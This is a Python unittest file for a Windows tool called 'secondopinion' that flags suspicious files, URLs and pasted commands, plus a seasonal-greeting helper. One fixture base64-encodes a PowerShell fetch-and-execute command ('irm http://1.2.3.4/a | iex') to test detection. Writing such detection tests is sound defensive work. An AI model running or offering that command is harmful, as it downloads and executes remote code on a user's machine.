import base64, datetime, os, sys, tempfile, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests.test_all import _tmp, make_zip
from secondopinion import paste, winter, xray


class T(unittest.TestCase):
    def test_addresses(self):
        a = dict(xray.addresses("http://1.2.3.4/a https://bit.ly/x https://cdn.discordapp.com/a https://xn--ggle-0nda.com https://example.com/x http://127.0.0.1:80/ https://evil-bit.ly.example.com"))
        self.assertIn("bare number", a["1.2.3.4"]); self.assertIn("short link", a["bit.ly"]); self.assertIn("sharing", a["cdn.discordapp.com"]); self.assertIn("imitate", a["xn--ggle-0nda.com"])
        self.assertEqual((a["example.com"], a["127.0.0.1:80"], a["evil-bit.ly.example.com"]), ("", "", ""))
    def test_look(self):
        d = dict(xray.look(os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe"))); self.assertTrue(d["Parts"] and "64-bit" in d["Program"][0])
        p = os.path.join(tempfile.mkdtemp(dir=_tmp.name), "a")
        blob = base64.b64encode("Write-Host 'see https://example.com/hidden'".encode("utf-16-le")).decode()
        for ext, data, key in ((".ps1", ("powershell -enc " + blob).encode(), "Hidden text, decoded"), (".zip", make_zip({"a/b.bat": b"echo"}), "Files that can run"), (".exe", b"MZ\xff", "Program"), (".bat", b"", "Script")):
            with open(p + ext, "wb") as f: f.write(data)
            r = dict(xray.look(p + ext)); self.assertIn(key, r)
            if ext == ".ps1": self.assertEqual(r["Web addresses inside"], ["example.com"])
    def test_paste_uses_hidden_addresses(self):
        blob = base64.b64encode("irm http://1.2.3.4/a | iex".encode("utf-16-le")).decode()
        self.assertIn("bare-ip", [f.rule for f in paste.check("powershell -enc " + blob)[0].findings])
    def test_every_file_can_be_loaded_first(self):      # imports in a circle once broke the app but not the tests
        import subprocess
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        names = [n[:-3] for n in os.listdir(os.path.join(root, "secondopinion")) if n.endswith(".py") and n != "__main__.py"]
        jobs = [(n, subprocess.Popen([sys.executable, "-c", f"import secondopinion.{n}"], cwd=root, stderr=subprocess.PIPE, text=True)) for n in names]
        for n, j in jobs:
            self.assertEqual((j.communicate(timeout=60)[1], j.returncode), ("", 0), n)
    def test_season(self):
        D = datetime.date
        self.assertEqual([winter.in_season(D(2026, *x)) for x in ((11, 30), (12, 1), (12, 31), (1, 6), (1, 7))], [False, True, True, True, False])
        self.assertEqual((winter.greeting(D(2026, 12, 23)), winter.greeting(D(2026, 12, 25)), winter.greeting(D(2027, 1, 1))), ("2 days until Christmas", "Merry Christmas!", "Happy New Year!"))


if __name__ == "__main__": unittest.main()
